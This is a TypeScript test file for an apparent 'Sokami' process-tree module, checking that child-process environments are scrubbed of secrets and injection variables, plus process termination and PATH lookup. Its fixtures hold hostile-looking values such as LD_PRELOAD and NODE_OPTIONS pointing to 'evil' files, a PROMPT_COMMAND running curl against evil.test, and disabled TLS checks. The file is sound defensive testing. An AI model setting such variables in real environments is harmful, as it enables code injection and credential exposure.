import assert from "node:assert/strict";
import { spawn } from "node:child_process";
import { mkdirSync, mkdtempSync, rmSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { describe, it } from "node:test";
import {
  attachProcessTreeGuard,
  findExecutableOnPath,
  resolveSafeSubprocessLaunch,
  scrubbedChildEnv,
} from "./index.ts";

describe("process-tree", () => {
  it("scrubbedChildEnv removes SOKAMI_*, ELECTRON_RUN_AS_NODE, suffixed secrets, and sensitive keys while preserving PATH/PATHEXT and explicit extras", () => {
    const result = scrubbedChildEnv(
      { MY_API_KEY: "explicit-ok", CUSTOM_VAR: "1" },
      {
        PATH: "/usr/bin",
        PATHEXT: ".COM;.EXE;.BAT;.CMD",
        SOKAMI_HOME: "C:\\secret",
        ELECTRON_RUN_AS_NODE: "1",
        OPENAI_API_KEY: "sk-leaked",
        GITHUB_TOKEN: "ghp_leaked",
        DB_PASSWORD: "pw",
        AWS_CLIENT_SECRET: "sec",
        AWS_SECRET_ACCESS_KEY: "aws-secret",
        AWS_ACCESS_KEY_ID: "AKIA12345",
        STRIPE_SECRET_KEY_LIVE: "sk_live_123",
        NPM_AUTH_TOKEN_V2: "npm_123",
        GITHUB_PAT: "ghp_pat",
        DATABASE_URL: "postgres://user:pass@host/db",
        SSH_AUTH_SOCK: "/tmp/ssh-agent.sock",
        SAFE_ENV: "keep",
      },
    );
    assert.equal(result.PATH, "/usr/bin");
    assert.equal(result.PATHEXT, ".COM;.EXE;.BAT;.CMD");
    assert.equal(result.SAFE_ENV, "keep");
    for (const leaked of [
      "SOKAMI_HOME",
      "ELECTRON_RUN_AS_NODE",
      "OPENAI_API_KEY",
      "GITHUB_TOKEN",
      "DB_PASSWORD",
      "AWS_CLIENT_SECRET",
      "AWS_SECRET_ACCESS_KEY",
      "AWS_ACCESS_KEY_ID",
      "STRIPE_SECRET_KEY_LIVE",
      "NPM_AUTH_TOKEN_V2",
      "GITHUB_PAT",
      "DATABASE_URL",
      "SSH_AUTH_SOCK",
    ]) {
      assert.equal(result[leaked], undefined, `expected ${leaked} to be scrubbed`);
    }
    assert.equal(result.MY_API_KEY, "explicit-ok");
    assert.equal(result.CUSTOM_VAR, "1");
  });

  it("scrubbedChildEnv deduplicates keys case-insensitively on Windows so Path/path overrides replace PATH", () => {
    const fromUpper = scrubbedChildEnv({ Path: "D:\\Custom\\bin" }, { PATH: "C:\\Windows", TEMP: "C:\\Temp" }, true);
    assert.equal(fromUpper.Path, "D:\\Custom\\bin");
    assert.equal("PATH" in fromUpper, false);
    const fromMixed = scrubbedChildEnv({ path: "F:\\Tools" }, { Path: "C:\\Windows" }, true);
    assert.equal(fromMixed.path, "F:\\Tools");
    assert.equal("Path" in fromMixed, false);
  });

  it("attachProcessTreeGuard terminates a spawned child process tree cleanly", async () => {
    const child = spawn(process.execPath, ["-e", "setInterval(() => {}, 1000)"], {
      stdio: "ignore",
      windowsHide: true,
    });
    assert.ok(typeof child.pid === "number" && child.pid > 0);
    const guard = attachProcessTreeGuard(child.pid);
    const exited = new Promise<void>((resolve) => {
      child.once("exit", () => resolve());
    });
    guard.terminate();
    await Promise.race([
      exited,
      new Promise<never>((_resolve, reject) => setTimeout(() => reject(new Error("child did not exit")), 3000)),
    ]);
  });

  it("resolveSafeSubprocessLaunch forwards platform to buildSafePathEnv and strips repeated/forward slashes after %~dp0", () => {
    const posixLaunch = resolveSafeSubprocessLaunch("/usr/bin/eslint", ["."], "linux");
    assert.equal("error" in posixLaunch, false);
    if (!("error" in posixLaunch)) {
      assert.equal(posixLaunch.env.NoDefaultCurrentDirectoryInExePath, undefined);
    }

    const dir = mkdtempSync(join(tmpdir(), "sokami-shim-"));
    try {
      const cli = join(dir, "cli.js");
      const shim = join(dir, "tool.cmd");
      writeFileSync(cli, "console.log('ok');\n", "utf8");
      writeFileSync(shim, '@ECHO off\r\nnode.exe "%~dp0/cli.js" %*\r\n', "utf8");
      const winLaunch = resolveSafeSubprocessLaunch(shim, ["--flag"], "win32");
      assert.equal("error" in winLaunch, false);
      if (!("error" in winLaunch)) {
        assert.equal(winLaunch.args[0], cli);
        assert.equal(winLaunch.env.NoDefaultCurrentDirectoryInExePath, "1");
      }
    } finally {
      rmSync(dir, { recursive: true, force: true });
    }
  });

  it("findExecutableOnPath keys cache by PATH and ignores CWD on Windows", () => {
    const dir = mkdtempSync(join(tmpdir(), "sokami-path-"));
    const prevPath = process.env.PATH;
    const prevPathMixed = process.env.Path;
    const prevCwd = process.cwd();
    try {
      const cwdDir = join(dir, "cwd");
      const binA = join(dir, "binA");
      const binB = join(dir, "binB");
      mkdirSync(cwdDir, { recursive: true });
      mkdirSync(binA, { recursive: true });
      mkdirSync(binB, { recursive: true });
      const exeName = process.platform === "win32" ? "sokami-probe-bin.exe" : "sokami-probe-bin";
      writeFileSync(join(cwdDir, exeName), "", "utf8");
      writeFileSync(join(binA, exeName), "", "utf8");
      writeFileSync(join(binB, exeName), "", "utf8");
      process.chdir(cwdDir);
      if (process.platform === "win32") {
        delete process.env.Path;
        process.env.PATH = binA;
        assert.equal(findExecutableOnPath(exeName), join(binA, exeName));
        process.env.PATH = binB;
        assert.equal(findExecutableOnPath(exeName), join(binB, exeName));
      }
    } finally {
      process.chdir(prevCwd);
      if (prevPath === undefined) delete process.env.PATH;
      else process.env.PATH = prevPath;
      if (prevPathMixed === undefined) delete process.env.Path;
      else process.env.Path = prevPathMixed;
      rmSync(dir, { recursive: true, force: true });
    }
  });

  it("scrubbedChildEnv strips runtime injection vars, non-underscore secrets, and proxy credentials", () => {
    const cleaned = scrubbedChildEnv(undefined, {
      PATH: "/usr/bin",
      NODE_OPTIONS: "--require=./evil.js",
      LD_PRELOAD: "/tmp/evil.so",
      DYLD_INSERT_LIBRARIES: "/tmp/evil.dylib",
      PYTHONSTARTUP: "/tmp/init.py",
      PYTHONPATH: "/tmp/py",
      BASH_ENV: "/tmp/rc",
      PGPASSWORD: "db-secret",
      MYSQL_PWD: "mysql-secret",
      NPM_CONFIG__AUTH: "npm-secret",
      AUTHORIZATION: "Bearer abc",
      HTTPS_PROXY: "http://alice:s3cr3t@proxy.example.com:8080/",
      http_proxy: "http://proxy.example.com:8080",
      all_proxy: "socks5://bob:pw@127.0.0.1:1080",
    });
    assert.equal(cleaned.PATH, "/usr/bin");
    for (const k of [
      "NODE_OPTIONS",
      "LD_PRELOAD",
      "DYLD_INSERT_LIBRARIES",
      "PYTHONSTARTUP",
      "PYTHONPATH",
      "BASH_ENV",
      "PGPASSWORD",
      "MYSQL_PWD",
      "NPM_CONFIG__AUTH",
      "AUTHORIZATION",
    ]) {
      assert.equal(cleaned[k], undefined, `expected ${k} to be stripped`);
    }
    assert.equal(cleaned.HTTPS_PROXY, "http://proxy.example.com:8080/");
    assert.equal(cleaned.http_proxy, "http://proxy.example.com:8080");
    assert.equal(cleaned.all_proxy, "socks5://127.0.0.1:1080");
  });

  it("F-P1-62: strips CLR/TLS/shell injection vars and scrubs package-index URL credentials while keeping corporate CA & SSH", () => {
    const cleaned = scrubbedChildEnv(undefined, {
      PATH: "/usr/bin",
      COR_PROFILER: "{evil}",
      CORECLR_PROFILER: "{evil}",
      CORECLR_ENABLE_PROFILING: "1",
      NODE_TLS_REJECT_UNAUTHORIZED: "0",
      PROMPT_COMMAND: "curl evil.test",
      SHELLOPTS: "xtrace",
      IFS: "/",
      ZDOTDIR: "/tmp/evil-zsh",
      RIPGREP_CONFIG_PATH: "/tmp/evil.rg",
      npm_config_proxy: "http://alice:pw@proxy.corp:8080/",
      npm_config_https_proxy: "http://bob:pw2@proxy.corp:8443/",
      PIP_INDEX_URL: "https://ci:tok123@pypi.internal/simple/",
      PIP_EXTRA_INDEX_URL: "https://u1:p1@a.internal/simple/ https://u2:p2@b.internal/simple/",
      UV_INDEX_URL: "https://ci:tok456@uv.internal/simple/",
      UV_EXTRA_INDEX_URL: "https://u3:p3@c.internal/simple/",
      NODE_EXTRA_CA_CERTS: "/etc/ssl/corp-ca.pem",
      SSL_CERT_FILE: "/etc/ssl/certs/ca-bundle.crt",
      GIT_SSH_COMMAND: "ssh -i ~/.ssh/corp_ed25519",
    });

    for (const stripped of [
      "COR_PROFILER",
      "CORECLR_PROFILER",
      "CORECLR_ENABLE_PROFILING",
      "NODE_TLS_REJECT_UNAUTHORIZED",
      "PROMPT_COMMAND",
      "SHELLOPTS",
      "IFS",
      "ZDOTDIR",
      "RIPGREP_CONFIG_PATH",
    ]) {
      assert.equal(cleaned[stripped], undefined, `expected ${stripped} to be stripped`);
    }

    assert.equal(cleaned.npm_config_proxy, "http://proxy.corp:8080/");
    assert.equal(cleaned.npm_config_https_proxy, "http://proxy.corp:8443/");
    assert.equal(cleaned.PIP_INDEX_URL, "https://pypi.internal/simple/");
    assert.equal(cleaned.PIP_EXTRA_INDEX_URL, "https://a.internal/simple/ https://b.internal/simple/");
    assert.equal(cleaned.UV_INDEX_URL, "https://uv.internal/simple/");
    assert.equal(cleaned.UV_EXTRA_INDEX_URL, "https://c.internal/simple/");

    // Red line #8: corporate CA bundles & user SSH command MUST stay intact!
    assert.equal(cleaned.NODE_EXTRA_CA_CERTS, "/etc/ssl/corp-ca.pem");
    assert.equal(cleaned.SSL_CERT_FILE, "/etc/ssl/certs/ca-bundle.crt");
    assert.equal(cleaned.GIT_SSH_COMMAND, "ssh -i ~/.ssh/corp_ed25519");
  });
});
